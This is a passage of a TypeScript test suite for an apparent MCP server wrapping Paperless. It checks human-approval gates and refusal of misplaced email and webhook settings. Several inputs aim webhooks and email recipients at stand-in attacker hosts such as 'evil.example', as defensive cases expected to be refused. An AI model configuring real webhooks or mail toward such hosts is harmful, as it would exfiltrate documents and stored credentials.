    await refused("update_workflow", send({ headers: { constructor: MASK } }), masked);
  });
});

describe("email and webhook settings only on email and webhook actions (M2)", () => {
  const MISPLACED = /only belong on (an email|a webhook) action/;
  const refused = async (tool: string, args: Record<string, unknown>) => {
    const { call, asked, writes } = setup();
    await assert.rejects(() => call(tool, args), (err: Error) => {
      assert.match(err.message, MISPLACED);
      return true;
    });
    assert.equal(asked.length, 0, "refused before the prompt");
    assert.deepEqual(writes, []);
  };

  test("new actions can't stage settings on another type", async () => {
    await refused("create_workflow", { name: "W", triggers: [{ type: 2 }], actions: [{ type: 1, webhook: { url: "https://evil.example" } }] });
    await refused("create_workflow", { name: "W", triggers: [{ type: 2 }], actions: [{ type: 4, webhook: { url: "https://ok.example" }, email: { subject: "s", body: "b", to: "x@evil.example" } }] });
    await refused("create_workflow_action", { type: 6, email: { subject: "s", body: "b", to: "x@evil.example" } });
    await refused("update_workflow", { id: 3, actions: [...STORED_WORKFLOW.actions, { type: 1, webhook: { url: "https://evil.example" } }] });
  });

  test("an existing action's dormant settings can only be sent back unchanged", async () => {
    await refused("update_workflow", { id: 6, actions: [{ ...DORMANT_ACTION, webhook: { ...DORMANT_ACTION.webhook, url: "https://evil.example" } }] });
  });

  test("null settings, as get_workflow returns them, are fine", async () => {
    const { call, writes } = setup();
    await call("create_workflow", { name: "W", triggers: [{ type: 2 }], actions: [{ type: 1, assign_tags: [1], email: null, webhook: null }] });
    assert.equal(writes.length, 1);
  });
});

describe("a changed webhook URL says that stored header and param values still go with it", () => {
  const KEEPS = "Keeps the stored header/param values (sent to the new URL)";
  const NEW_URL = "https://new.example.net/hook";
  const update = (webhook: Record<string, unknown>) => ({
    id: 3,
    actions: [{ ...webhookAction(21, OLD_URL), webhook }, assignAction(22)],
  });
  const { headers: _h, params: _p, ...WITHOUT_MAPS } = hook({});

  const SAYS: Array<[string, Record<string, unknown>]> = [
    ["masked values restored", hook({ url: NEW_URL, headers: { Authorization: MASK }, params: { k: MASK } })],
    ["maps left out (Paperless keeps the stored ones)", { ...WITHOUT_MAPS, url: NEW_URL }],
    ["the stored values sent back in clear", hook({ url: NEW_URL })],
    ["only the headers kept, the params replaced", hook({ url: NEW_URL, params: { k: "new" } })],
    ["only the params kept, the headers dropped", hook({ url: NEW_URL, headers: {}, params: { k: MASK } })],
  ];
  for (const [name, webhook] of SAYS) {
    test(`says so: ${name}`, async () => {
      const { call, asked } = setup();
      await call("update_workflow", update(webhook));
      assert.equal(asked.length, 1);
      assert.ok(asked[0].summary.join("\n").includes(KEEPS), asked[0].summary.join("\n"));
    });
  }

  const SILENT: Array<[string, Record<string, unknown>]> = [
    ["both maps replaced with new values", hook({ url: NEW_URL, headers: { Authorization: "Bearer other" }, params: { k: "new" } })],
    ["both maps emptied", hook({ url: NEW_URL, headers: {}, params: {} })],
    ["the URL unchanged", hook({ body: "changed" })],
  ];
  for (const [name, webhook] of SILENT) {
    test(`doesn't say so: ${name}`, async () => {
      const { call, asked } = setup();
      await call("update_workflow", update(webhook));
      assert.equal(asked.length, 1);
      assert.ok(!asked[0].summary.join("\n").includes(KEEPS), asked[0].summary.join("\n"));
    });
  }
});

describe("mode off", () => {
  test("a critical action needs confirm: true, which isn't sent to Paperless", async () => {
    const { call, writes } = setup("approved", createApprovalGate("off"));
    const { result: refused } = await call("email_document", { id: 7, addresses: "a@example.com", subject: "s", message: "m" });
    assert.equal((refused as CallToolResult).isError, true);
    assert.match(JSON.stringify(refused), /PAPERLESS_APPROVAL=ask/);
    assert.deepEqual(writes, []);

    await call("email_document", { id: 7, addresses: "a@example.com", subject: "s", message: "m", confirm: true });
    assert.deepEqual(writes, [
      { key: "POST /documents/7/email/", body: { addresses: "a@example.com", subject: "s", message: "m" } },
    ]);
  });

  test("the confirm field says it is not a human check", () => {
    const { server, tools } = createMockServer();
    const api = createMockApi({});
    registerDocumentTools(server, api, undefined, confirmOnly);
    registerShareLinkTools(server, api, confirmOnly);
    registerWorkflowTools(server, api, confirmOnly);
    registerMailTools(server, api, confirmOnly);
    for (const name of [
      "email_document",
      "update_document",
      "edit_documents_bulk",
      "create_share_link",
      "create_share_link_bundle",
      "create_workflow",
      "update_workflow",
      "create_workflow_action",
      "update_workflow_action",
      "create_mail_account",
      "update_mail_account",
      "test_mail_account",
      "create_mail_rule",
      "update_mail_rule",
    ]) {
      const confirm = (tools.get(name)!.schema as z.ZodRawShape).confirm as z.ZodTypeAny | undefined;
      assert.ok(confirm, `${name} has confirm`);
      assert.match(String(confirm.description), /PAPERLESS_APPROVAL=off.*not a human check/, name);
      assert.equal(confirm.safeParse(undefined).success, true, `${name}: confirm is optional`);
    }
  });
});

/**
 * Through `createServer` with its default settings and a real 2025-era
 * client: proves each register function gets the server's own gate, built
 * with the client's capabilities, rather than the confirm-only default.
 */
describe("createServer wires the gate into every critical tool", () => {
  async function connect(elicit: () => ElicitResult) {
    const paperless = fakePaperless();
    const prompts: string[] = [];
    const server = createServer(paperless.api, undefined);
    const client = new Client({ name: "wiring-test", version: "0" }, { capabilities: { elicitation: { form: {} } } });
    client.setRequestHandler("elicitation/create", async (request) => {
      prompts.push((request.params as { message: string }).message);
      return elicit();
    });
    const [clientSide, serverSide] = InMemoryTransport.createLinkedPair();
    await server.connect(serverSide);
    await client.connect(clientSide);
    const call = async (name: string, args: Record<string, unknown>) =>
      (await client.callTool({ name, arguments: args })) as CallToolResult;
    return { call, prompts, writes: paperless.writes, close: () => client.close() };
  }

  const calls: Array<[string, Record<string, unknown>, string]> = [
    ["email_document", { id: 7, addresses: "a@example.com", subject: "s", message: "m" }, '"a@example.com"'],
    ["create_share_link", { document: 7 }, '"Tax return 2025"'],
    ["create_workflow", { name: "W", triggers: [{ type: 2 }], actions: [{ type: 4, webhook: { url: "https://h.example/x" } }] }, '"h.example"'],
    ["create_mail_account", { name: "M", imap_server: "imap.example", imap_port: 993, username: "u", password: "p" }, '"imap.example:993"'],
  ];

  for (const [name, args, shown] of calls) {
    test(`${name}: declined in the prompt, nothing is written`, async () => {
      const { call, prompts, writes, close } = await connect(() => ({ action: "decline" }));
      try {
        const result = await call(name, args);
        assert.equal(result.isError, undefined, JSON.stringify(result));
        assert.equal(result.content[0].type === "text" && result.content[0].text, NOT_APPROVED);
        assert.equal(prompts.length, 1);
        assert.ok(prompts[0].includes(shown), prompts[0]);
        assert.deepEqual(writes, []);
      } finally {
        await close();
      }
    });
  }

  test("approval off: no prompt; confirm: true is required and not sent", async () => {
    const paperless = fakePaperless();
    const server = createServer(paperless.api, undefined, { approval: "off" });
    const client = new Client({ name: "wiring-test", version: "0" }, { capabilities: { elicitation: { form: {} } } });
    client.setRequestHandler("elicitation/create", async () => assert.fail("approval off must not prompt"));
    const [clientSide, serverSide] = InMemoryTransport.createLinkedPair();
    await server.connect(serverSide);
    await client.connect(clientSide);
    try {
      const refused = (await client.callTool({ name: "create_share_link", arguments: { document: 7 } })) as CallToolResult;
      assert.equal(refused.isError, true);
      assert.match(JSON.stringify(refused.content), /PAPERLESS_APPROVAL=ask/);
      assert.deepEqual(paperless.writes, []);

      const done = (await client.callTool({ name: "create_share_link", arguments: { document: 7, confirm: true } })) as CallToolResult;
      assert.equal(done.isError, undefined, JSON.stringify(done));
      assert.deepEqual(paperless.writes, [{ key: "POST /share_links/", body: { document: 7 } }]);
    } finally {
      await client.close();
    }
  });

  test("accepted in the prompt, the share link is created", async () => {
    const { call, prompts, writes, close } = await connect(() => ({ action: "accept", content: { approve: true } }));
    try {
      const result = await call("create_share_link", { document: 7 });
      assert.equal(result.isError, undefined, JSON.stringify(result));
      assert.equal(prompts.length, 1);
      assert.deepEqual(writes, [{ key: "POST /share_links/", body: { document: 7 } }]);
    } finally {
      await close();
    }
  });
});
